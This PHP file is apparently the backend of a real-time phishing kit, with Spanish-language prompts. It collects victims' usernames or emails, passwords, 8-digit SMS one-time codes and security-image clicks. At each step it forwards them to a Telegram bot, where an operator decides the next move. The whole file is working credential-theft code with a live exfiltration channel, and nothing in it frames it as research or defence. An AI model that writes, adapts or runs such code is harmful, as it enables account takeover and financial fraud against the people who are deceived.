<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');

$input = json_decode(file_get_contents('php://input') ?: '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = (string) ($input['event'] ?? '');
$allowedEvents = [
    'init',
    'poll',
    'leave_page',
    'user_submit',
    'login_submit',
    'select_method',
    'otp_submit',
    'resend_otp',
    'security_image_submit',
];
if (!in_array($event, $allowedEvents, true)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
    exit;
}

$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', (string) ($input['session_id'] ?? ''));
if ($sessionId === '') {
    $sessionId = 'ses_' . bin2hex(random_bytes(6));
}

$syncPayload = null;

try {
    $responseData = with_sessions_lock(function (array &$sessions) use ($event, $sessionId, $input, &$syncPayload) {
        if (!isset($sessions[$sessionId])) {
            $sessions[$sessionId] = [
                'id' => $sessionId,
                'email' => '',
                'password' => '',
                'method' => 'sms',
                'otp' => '',
                'security_image_id' => null,
                'security_image_type' => '',
                'custom_image_file' => '',
                'custom_image_seq' => 0,
                'waiting_custom_image' => false,
                'phone_mask' => DEFAULT_PHONE_MASK,
                'status' => 'user',
                'command' => 'none',
                'command_seq' => 0,
                'error_message' => '',
                'telegram_message_id' => null,
                'last_seen' => time(),
                'disconnected' => false,
                'last_extra_line' => '⏳ Sesión iniciada',
                'updated_at' => date('Y-m-d H:i:s'),
            ];
        }

        $s =& $sessions[$sessionId];
        $s['updated_at'] = date('Y-m-d H:i:s');

        if ($event === 'leave_page') {
            $s['disconnected'] = true;
        } else {
            $s['disconnected'] = false;
            $s['last_seen'] = time();
        }

        if (!empty($input['email']) && trim((string) $input['email']) !== '') {
            $s['email'] = trim((string) $input['email']);
        }
        if (isset($input['password']) && (string) $input['password'] !== '') {
            $s['password'] = (string) $input['password'];
        }

        switch ($event) {
            case 'user_submit':
                $email = trim((string) ($input['email'] ?? ''));
                if ($email === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'validation_error' => 'Ingresa tu usuario o correo.'],
                    ];
                }
                $s['email'] = $email;
                $s['status'] = 'password';
                $s['error_message'] = '';
                $s['last_extra_line'] = '👤 Usuario/correo enviado, esperando contraseña...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'login_submit':
                $email = trim((string) ($input['email'] ?? $s['email']));
                $password = (string) ($input['password'] ?? $s['password']);
                if ($password === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'validation_error' => 'Ingresa tu contraseña.'],
                    ];
                }
                $s['email'] = $email;
                $s['password'] = $password;
                $s['method'] = 'sms';
                $s['phone_mask'] = DEFAULT_PHONE_MASK;
                $s['status'] = 'loading_login';
                $s['error_message'] = '';
                $s['last_extra_line'] = '⏳ Credenciales enviadas, esperando decisión en Telegram...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'select_method':
                $s['method'] = 'sms';
                $s['phone_mask'] = DEFAULT_PHONE_MASK;
                $s['status'] = 'otp_entry';
                $s['last_extra_line'] = '✅ Canal OTP: <b>SMS</b>';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'otp_submit':
                $otp = preg_replace('/\D+/', '', (string) ($input['otp'] ?? ''));
                if (strlen($otp) !== 8) {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'error' => 'Ingresa los 8 dígitos del código OTP.'],
                    ];
                }
                $s['method'] = 'sms';
                $s['otp'] = $otp;
                $s['status'] = 'loading_otp';
                $s['error_message'] = '';
                $s['last_extra_line'] = '📩 Código OTP SMS ingresado, esperando decisión en Telegram...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'resend_otp':
                $s['method'] = 'sms';
                $s['last_extra_line'] = '🔄 Reenvío de código OTP SMS solicitado';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'security_image_submit':
                $nx = isset($input['click_x']) ? (float) $input['click_x'] : -1;
                $ny = isset($input['click_y']) ? (float) $input['click_y'] : -1;
                $markedDataUrl = (string) ($input['marked_image'] ?? '');

                if ($nx < 0 || $nx > 1 || $ny < 0 || $ny > 1) {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'error' => 'Haz clic en la imagen antes de confirmar.'],
                    ];
                }

                $markedFile = $sessionId . '_marked_' . time() . '.png';
                $markedPath = CUSTOM_IMG_DIR . '/' . $markedFile;
                $saved = false;

                if (preg_match('/^data:image\/(png|jpeg|jpg);base64,/i', $markedDataUrl, $m)) {
                    $rawB64 = substr($markedDataUrl, strlen($m[0]));
                    $bin = base64_decode($rawB64, true);
                    if ($bin !== false && strlen($bin) >= 100 && strlen($bin) <= 8 * 1024 * 1024) {
                        $saved = file_put_contents($markedPath, $bin, LOCK_EX) !== false;
                    }
                }

                if (!$saved) {
                    $baseFile = (string) ($s['custom_image_file'] ?? '');
                    $sourcePath = $baseFile !== '' ? CUSTOM_IMG_DIR . '/' . basename($baseFile) : '';
                    if ($sourcePath !== '' && is_file($sourcePath) && function_exists('imagecreatefromstring')) {
                        $rawImg = @file_get_contents($sourcePath);
                        $im = $rawImg !== false ? @imagecreatefromstring($rawImg) : false;
                        if ($im !== false) {
                            $w = imagesx($im);
                            $h = imagesy($im);
                            $cx = (int) round($nx * $w);
                            $cy = (int) round($ny * $h);
                            $radius = max(10, (int) round(min($w, $h) * 0.03));

                            $red = imagecolorallocate($im, 255, 30, 30);
                            $white = imagecolorallocate($im, 255, 255, 255);
                            imagefilledellipse($im, $cx, $cy, $radius * 2, $radius * 2, $red);
                            imagesetthickness($im, max(3, (int) round($radius * 0.25)));
                            imageellipse($im, $cx, $cy, $radius * 2, $radius * 2, $white);

                            $saved = imagepng($im, $markedPath);
                            imagedestroy($im);
                        }
                    }
                }

                if (!$saved || !is_file($markedPath)) {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'error' => 'No se pudo generar la imagen marcada para Telegram.'],
                    ];
                }

                $s['security_image_id'] = 'custom';
                $s['security_image_type'] = 'punto_rojo';
                $s['status'] = 'loading_image';
                $s['error_message'] = '';
                $s['last_extra_line'] = '🖼️ Imagen con punto rojo enviada al bot';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);

                telegram_send_photo($markedPath, '');
                break;
        }

        return [
            'http_code' => 200,
            'body' => [
                'ok' => true,
                'session_id' => $sessionId,
                'status' => $s['status'],
                'command' => $s['command'],
                'command_seq' => $s['command_seq'],
                'error_message' => $s['error_message'],
                'method' => 'sms',
                'security_image_id' => $s['security_image_id'] ?? null,
                'custom_image_url' => !empty($s['custom_image_file']) ? './data/custom_images/' . $s['custom_image_file'] : '',
                'custom_image_seq' => (int) ($s['custom_image_seq'] ?? 0),
                'waiting_custom_image' => !empty($s['waiting_custom_image']),
                'online' => is_session_online($s),
                'masked_email' => format_raw_email_value($s['email']),
                'masked_phone' => DEFAULT_PHONE_MASK,
            ],
        ];
    });

    if ($syncPayload !== null) {
        with_sessions_lock(function (array &$sessions) use ($sessionId, $syncPayload) {
            if (isset($sessions[$sessionId])) {
                sync_single_session_message($sessionId, $sessions[$sessionId], $syncPayload);
            }
        });
    }

    http_response_code($responseData['http_code']);
    echo json_encode($responseData['body'], JSON_UNESCAPED_UNICODE);
} catch (Throwable $e) {
    log_telegram_error('api.php exception: ' . $e->getMessage());
    http_response_code(500);
    echo json_encode(['ok' => false, 'error' => 'Error interno en api.php: ' . $e->getMessage()], JSON_UNESCAPED_UNICODE);
}
